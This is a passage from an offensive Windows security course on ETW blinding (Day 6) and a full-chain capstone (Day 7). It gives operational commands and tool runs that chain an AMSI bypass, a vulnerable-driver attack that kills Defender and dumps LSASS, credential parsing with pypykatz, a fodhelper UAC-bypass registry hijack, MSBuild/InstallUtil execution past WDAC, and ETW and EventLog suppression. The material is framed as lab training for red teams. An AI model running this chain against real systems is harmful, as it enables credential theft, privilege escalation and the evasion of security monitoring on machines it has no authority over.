# offensive-windows-boundaries (continued - part 31)

        // Optional input data from argv[3]
        BYTE inputData[256] = {0};
        DWORD inputSize = 0;
        if (argc >= 4) {
            // Parse hex string: "4142434445" -> bytes
            const char* hex = argv[3];
            for (int i = 0; hex[i] && hex[i+1] && i/2 < 256; i += 2) {
                sscanf(&hex[i], "%2hhX", &inputData[i/2]);
                inputSize++;
            }
        }

        SendTestIOCTL(devicePath, ioctl,
                      inputSize ? inputData : NULL, inputSize);
    } else {
        printf("\n==========================================================\n");
        printf("USAGE: %s <device_path> <ioctl_hex> [input_hex]\n\n", argv[0]);
        printf("Examples:\n");
        printf("  %s \\\\.\\RTCore64 80002048\n", argv[0]);
        printf("  %s \\\\.\\TestDriver 00220003 48656C6C6F\n", argv[0]);
        printf("\nIOCTL Decoder - Known BYOVD IOCTLs:\n\n");

        // Decode some well-known IOCTLs as examples
        DecodeIOCTL(0x80002048);  // RTCore64 read
        printf("\n");
        DecodeIOCTL(0x9B0C1EC4);  // dbutil read
        printf("\n");
        DecodeIOCTL(0xC3502004);  // GDrv map physical
        printf("\n");
        DecodeIOCTL(0x8335003C);  // ProcExp kill process
    }

    printf("\n==========================================================\n");
    printf("NEXT STEPS:\n");
    printf("  1. Load HEVD for safe exploitation practice:\n");
    printf("     https://github.com/hacksysteam/HackSysExtremeVulnerableDriver\n");
    printf("  2. Use WinDbg to trace IOCTL handling:\n");
    printf("     bp <DriverName>!DeviceIoControlHandler\n");
    printf("     dt nt!_IRP @rcx; dt nt!_IO_STACK_LOCATION poi(@rcx+0xb8)\n");
    printf("  3. Check LOLDrivers for BYOVD candidates:\n");
    printf("     https://github.com/magicsword-io/LOLDrivers\n");
    printf("==========================================================\n");

    return 0;
}
```

```bash
cl src\driver_ioctl_lab.c /Fe:bin\driver_ioctl_lab.exe advapi32.lib setupapi.lib
sc.exe start BdApiUtil64
sc.exe start RTCore64
.\bin\driver_ioctl_lab.exe
.\bin\driver_ioctl_lab.exe \\.\RTCore64 80002048
```

### Practical Exercises

**Lab 6.1: ETW Architecture Reconnaissance**

1. Run `.\bin\etw_architecture.exe` - enumerate all active ETW sessions
2. Identify Defender sessions (MpWppTracing, MpWppCoreTracing)
3. Query the TI ETW provider: `logman query providers "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}"`
4. Map provider->session->consumer relationships for security telemetry
5. Document which sessions are protected vs unprotected

**Lab 6.2: Usermode ETW Patching with Verification**

1. Build and run `.\bin\etw_patch.exe` as admin
2. Verify test.etl shows 5 events before patch, 0 after patch:
   ```
   tracerpt test.etl -summary summary.txt
   type summary.txt
   ```
3. Run the tool again - observe that child processes get fresh ntdll (unpatched)
4. Compare: patched process vs unpatched process in Process Monitor

**Lab 6.3: Threat Intelligence ETW Evasion**

1. Run `.\bin\ti_etw_analysis.exe` as admin
2. Observe three memory allocation techniques:
   - VirtualAlloc RWX (triggers TI event)
   - VirtualProtect RW->RX (triggers TI event)
   - Shared section mapping (evades TI event)
3. Understand why TI events aren't captured in usermode trace (PPL-protected delivery)
4. Verify the architectural difference: shared sections bypass TI-triggering kernel functions

**Lab 6.4: Event Log Tampering and Phant0m**

1. Run `.\bin\etw_session_tamper.exe` as admin
2. Observe session enumeration (30+ active sessions)
3. Watch Phant0m suspend EventLog threads for 5 seconds
4. Note that session tampering is blocked (2026 protections)
5. Verify threads are properly resumed (suspend count goes to 0)

**Lab 6.5: Comprehensive ETW Blinding**

1. Run `.\bin\etw_blinder.exe` as admin
2. Verify all three modules execute:
   - Module 1: EtwEventWrite patched and verified
   - Module 2: Phant0m suspends 4+ wevtsvc.dll threads
   - Module 3: Session manipulation (some protected, some not)
3. Observe the 3-second EventLog freeze
4. Check Event Viewer for gap in logs during suspension period

**Lab 6.6: Threat Intelligence ETW Analysis (WinDbg - Advanced)**

1. Set up kernel debugging (VirtualKD-Redux or kdnet)
2. Find `nt!EtwThreatIntProvRegHandle` in WinDbg:
   ```
   dq nt!EtwThreatIntProvRegHandle L1
   ```
3. Walk the ETW registration structures to `_ETW_GUID_ENTRY`
4. Examine the `EnableInfo` array - identify active consumers
5. (Optional) Disable TI events by zeroing `IsEnabled` and observe Defender behavior

### Key Takeaways

- **ETW is the telemetry backbone** - blind it and the entire defensive stack loses visibility
- **Usermode ETW patching is easy** - 4-byte patch to `EtwEventWrite` suppresses all usermode events
- **Threat Intelligence ETW is the hard target** - kernel-level provider, requires kernel access to disable
- **Phant0m thread suspension works** - freezes EventLog without generating service stop events
- **Session tampering is increasingly protected** - EventLog sessions hardened, but custom sessions may be vulnerable
- **TI ETW evasion via shared sections** - NtMapViewOfSection bypasses VirtualProtect/VirtualAlloc that trigger TI events
- **All tools provide concrete proof** - test.etl files, thread suspension counts, and session queries verify techniques work
- **This completes the OS security boundary picture**: Recon -> AMSI -> PPL -> Sandbox -> WDAC/ASR -> ETW

### Discussion Questions

1. Why is patching `EtwEventWrite` insufficient against a well-configured EDR? (Hint: Kernel TI ETW)
2. What's the detection asymmetry between ETW patching (4 bytes) and detecting the patch?
3. How would you design a tamper-resistant ETW consumer in 2026?
4. Why does the Threat Intelligence ETW provider require PPL? What would happen without it?
5. How does Phant0m compare to stopping the EventLog service from a detection perspective?
6. What's the relationship between Day 3 (PPL bypass) and Day 6 (ETW) in a real operation?
7. Why can't we capture TI events in a usermode trace session? (Hint: PPL-protected delivery)
8. How does shared section mapping evade TI ETW when VirtualProtect doesn't?

## Day 7: Full Chain Capstone - Breaking All Windows Security Boundaries

- **Goal**: Integrate techniques from Days 1–6 into a complete operational chain that bypasses every Windows security boundary covered this week. Demonstrate that these boundaries are **layered** - each must be defeated in sequence.
- **Activities**:
  - _Reading_:
    - [Microsoft - Windows Security Stack Overview](https://learn.microsoft.com/en-us/windows/security/) - Complete picture of layered defense
    - [SpecterOps - DVCP](https://specterops.io/blog/category/research/)
    - [MITRE ATT&CK Defense Evasion](https://attack.mitre.org/tactics/TA0005/) - Technique mapping
    - [ZDI Blog](https://www.zerodayinitiative.com/blog)
  - _Online Resources_:
    - [DEF CON 33 - Red Team Ops](https://www.youtube.com/results?search_query=defcon+33+red+team) - Modern red team chains
  - _Exercise_:
    - Build and execute a complete multi-stage chain
    - Document each stage's purpose and fallback options
    - Present chain to class with defensive recommendations
    - Prepare report mapping chain to MITRE ATT&CK

### The Full Chain: Days 1–6 in Sequence

```text
┌────────────────────────────────────────────────────────────────────────────┐
│              WEEK 7 FULL CHAIN - DEFEATING WINDOWS SECURITY BOUNDARIES     │
│                         (Based on Tested Tools)                            │
├────────────────────────────────────────────────────────────────────────────┤
│                                                                            │
│  STAGE 1: RECON (Day 1)                                                    │
│  ═══════════════════════                                                   │
│  │ Tools: unified_recon.exe, etw_architecture.exe, driver_ioctl_lab.exe    │
│  │ ├── Identify: Defender, EDR, Sysmon (31 ETW sessions found)             │
│  │ ├── Enumerate: VBS/HVCI, PPL processes, BYOVD drivers                   │
│  │ ├── Found: RTCore64 + BdApiUtil64 accessible                            │
│  │ └── Output: Attack plan tailored to THIS target                         │
│  │                                                                         │
│  ▼                                                                         │
│  STAGE 2: AMSI BYPASS (Day 2)                                              │
│  ═════════════════════════════                                             │
│  │ Tool: amsi_bypass_multi.exe                                             │
│  │ ├── Patch AmsiScanBuffer in current process                             │
│  │ ├── Or: Unhook amsi.dll via KnownDlls/suspended process                 │
│  │ └── Output: PowerShell/.NET runs without content inspection             │
│  │                                                                         │
│  │ WHY NOW: Need uninspected script execution for next stages              │
│  │ REALITY: Still work, but EDR may detect VirtualProtect                  │
│  │                                                                         │
│  ▼                                                                         │
│  STAGE 3: PPL BYPASS (Day 3) - REQUIRES ADMIN FIRST!                       │
│  ═════════════════════════════════════════════════════════                 │
│  │ Tools: defender_killer.exe OR ppl_bypass_rtcore.exe                     │
│  │ ├── Load BYOVD driver (BdApiUtil64.sys or RTCore64.sys)                 │
│  │ ├── Option A: Kill Defender (MsMpEng.exe) then dump LSASS               │
│  │ ├── Option B: Strip PPL via EPROCESS patching, then dump                │
│  │ └── Output: lsass.dmp (48.2 MB tested), credentials extracted           │
│  │                                                                         │
│  │ WHY NOW: Need creds for lateral movement                                │
│  │ Requires admin to load driver! Must do Stage 4 FIRST if not admin       │
│  │ defender_killer.exe successfully killed MsMpEng + dumped LSASS          │
│  │                                                                         │
│  ▼                                                                         │
│  STAGE 4: TOKEN ESCALATION (Day 4)                                         │
│  ══════════════════════════════════════════════════════════════            │
│  │ Tools: PrintSpoofer, GodPotato, fodhelper UAC bypass                    │
│  │ ├── If SeImpersonate: Use Potato attack -> SYSTEM                        │
│  │ ├── If Medium+Admin: UAC bypass (fodhelper) -> High integrity            │
│  │ ├── If Low integrity: Sandbox escape first                              │
│  │ └── Output: SYSTEM or High-integrity execution context                  │
│  │                                                                         │
│  │ WHY NOW: Need admin/SYSTEM to load BYOVD drivers (Stage 3)              │
│  │                                                                         │
│  ▼                                                                         │
│  STAGE 5: WDAC/ASR BYPASS (Day 5)                                          │
│  ══════════════════════════════════                                        │
│  │ Tools: MSBuild.exe, InstallUtil.exe (LOLBAS)                            │
│  │ ├── Use signed Windows binaries to execute despite WDAC                 │
│  │ ├── Bypass ASR rules via LOLBAS techniques                              │
│  │ ├── Deploy persistent payload past execution controls                   │
│  │ └── Output: Arbitrary code execution despite OS policy                  │
│  │                                                                         │
│  │ WHY NOW: Can now run our tools; need to blind telemetry                 │
│  │ REALITY: Some LOLBAS increasingly monitored, but still effective        │
│  │                                                                         │
│  ▼                                                                         │
│  STAGE 6: ETW BLINDING (Day 6)                                             │
│  ══════════════════════════════                                            │
│  │ Tool: etw_blinder_full.exe (TESTED AND WORKING)                         │
│  │ ├── Patch EtwEventWrite (usermode events) - VERIFIED                    │
│  │ ├── Suspend EventLog threads (Phant0m) - 4 threads suspended            │
│  │ ├── Attempt session manipulation - protected sessions blocked           │
│  │ └── Output: Usermode telemetry suppressed, EventLog frozen              │
│  │                                                                         │
│  │ WHY LAST: Must be in elevated context first (needs admin)               │
│  │ TESTED: etw_patch.exe proved 5 events before, 0 after (test.etl)        │
│  │ LIMITATION: Kernel ETW (TI provider) still active, requires BYOVD       │
│  │                                                                         │
│  ▼                                                                         │
│  OBJECTIVE ACHIEVED                                                        │
│  │ You now have:                                                           │
│  │ ├── Uninspected script execution (AMSI bypassed)                        │
│  │ ├── Credentials (PPL/LSASS bypassed via BYOVD)                          │
│  │ ├── SYSTEM context (token escalation)                                   │
│  │ ├── Arbitrary code execution (WDAC/ASR bypassed via LOLBAS)             │
│  │ └── Usermode telemetry suppressed (ETW patched, EventLog frozen)        │
│  │                                                                         │
│  │                                                                         │
│  │ CORRECTED CHAIN ORDER:                                                  │
│  │ Stage 1 (Recon) -> Stage 2 (AMSI) -> Stage 4 (Escalate to admin) ->     │
│  │ Stage 3 (PPL bypass with BYOVD) -> Stage 5 (WDAC) -> Stage 6 (ETW)      │
│  │                                                                         │
│  │                                                                         │
└────────────────────────────────────────────────────────────────────────────┘
```

### Capstone Assignment

#### Part A: Chain Design Document

Write a detailed operational plan that chains Days 1–6 techniques against a target Windows 11 workstation with:

- Windows Defender ATP enabled
- Sysmon with full logging
- WDAC in enforcement mode (default Microsoft policy)
- ASR rules in block mode
- PPL on Defender and LSASS

Your plan must include:

1. **Reconnaissance phase**: What do you enumerate first and how?
2. **Technique selection**: For each stage, which specific technique and why?
3. **Order justification**: Why this sequence? What breaks if you reorder?
4. **Fallback options**: If technique X fails at stage Y, what's plan B?
5. **MITRE ATT&CK mapping**: Map each stage to ATT&CK technique IDs

#### Part B: Practical Execution

Execute your chain in the lab environment using the ACTUAL TOOLS from Week 7:

Steps (using ACTUAL TESTED TOOLS from Week 7):

1. **Stage 1 - Recon**: Run Day 1 reconnaissance tools

   ```bash
   # System-level mitigation fingerprinting
   C:\Windows_Mitigations_Lab\bin\unified_recon.exe

   # ETW session enumeration (31 active sessions detected in testing)
   C:\Windows_Mitigations_Lab\bin\etw_architecture.exe

   # BYOVD driver detection (found RTCore64 and BdApiUtil64 in testing)
   C:\Windows_Mitigations_Lab\bin\driver_ioctl_lab.exe

   # MOTW status check
   C:\Windows_Mitigations_Lab\bin\motw_recon.exe check <downloaded_file>
   ```

   Document: VBS/HVCI status, AV/EDR processes, Sysmon, ETW sessions, BYOVD drivers, WDAC/ASR rules

2. **Stage 2 - AMSI**: Deploy AMSI bypass (Day 2 amsi_bypass_multi.c)

   ```bash
   # Test AMSI status first
   powershell -c "'AmsiScanBuffer'"  # Should trigger if AMSI active

   # Run AMSI bypass tool (patches EtwEventWrite, AmsiScanBuffer)
   C:\Windows_Mitigations_Lab\bin\amsi_bypass_multi.exe

   # Verify bypass
   powershell -c "[System.Management.Automation.AmsiUtils]"  # Should NOT alert
   ```

   Tool includes: Reflection bypass, memory patching, unhooking techniques

3. **Stage 3 - PPL**: Execute PPL bypass to dump LSASS (Day 3 tools)

   ```bash
   # Check PPL status
   C:\Windows_Mitigations_Lab\bin\ppl_checker.exe
   reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL

   # Option A: Kill Defender + dump LSASS (BdApiUtil64.sys)
   C:\Windows_Mitigations_Lab\bin\defender_killer.exe
   # Kills MsMpEng.exe (PPL-Antimalware), then dumps LSASS

   # Option B: EPROCESS patching (RTCore64.sys)
   C:\Windows_Mitigations_Lab\bin\ppl_bypass_rtcore.exe
   # Strips PPL protection via kernel memory write

   # Parse credentials
   pypykatz lsa minidump lsass.dmp
   ```

   Both methods tested and working in lab environment

4. **Stage 4 - Escalation**: Demonstrate token manipulation (Day 4 concepts)

   ```bash
   # Check current privileges
   whoami /priv | findstr SeImpersonate

   # If SeImpersonate available:
   # Use PrintSpoofer, GodPotato, or JuicyPotato

   # If UAC bypass needed:
   # fodhelper.exe registry hijack
   reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "cmd.exe" /f
   fodhelper.exe

   # Verify SYSTEM access
   whoami  # Should show NT AUTHORITY\SYSTEM
   ```

5. **Stage 5 - WDAC/ASR**: Execute code past WDAC using LOLBAS (Day 5 techniques)

   ```bash
   # Check WDAC status
   reg query HKLM\SYSTEM\CurrentControlSet\Control\CI /v UMCIAuditMode
   dir C:\Windows\System32\CodeIntegrity\CiPolicies\Active\

   # LOLBAS bypass examples:
   # MSBuild inline C# task
   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.csproj

   # InstallUtil assembly loading
   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.dll

   # Verify execution despite WDAC enforcement
   ```

6. **Stage 6 - ETW**: Blind telemetry with TESTED TOOLS (Day 6 - all working!)

   ```bash
   # Option A: Full blinding tool (combines all techniques)
   C:\Windows_Mitigations_Lab\bin\etw_blinder_full.exe
   # Expected output (from actual testing):
   #   [+] EtwEventWrite patched and verified
   #   [+] Suspended 4 wevtsvc.dll threads
   #   [+] EventLog FROZEN (3 sec test)
   #   [-] Protected sessions blocked (expected)

   # Option B: Individual techniques
   # Patch EtwEventWrite only
   C:\Windows_Mitigations_Lab\bin\etw_patch.exe
   # Creates test.etl: 5 events before patch, 0 after (VERIFIED)

   # Session tampering
   C:\Windows_Mitigations_Lab\bin\etw_session_tamper.exe
   # Phant0m thread suspension

   # TI ETW analysis
   C:\Windows_Mitigations_Lab\bin\ti_etw_analysis.exe
   # Demonstrates kernel-level ETW evasion
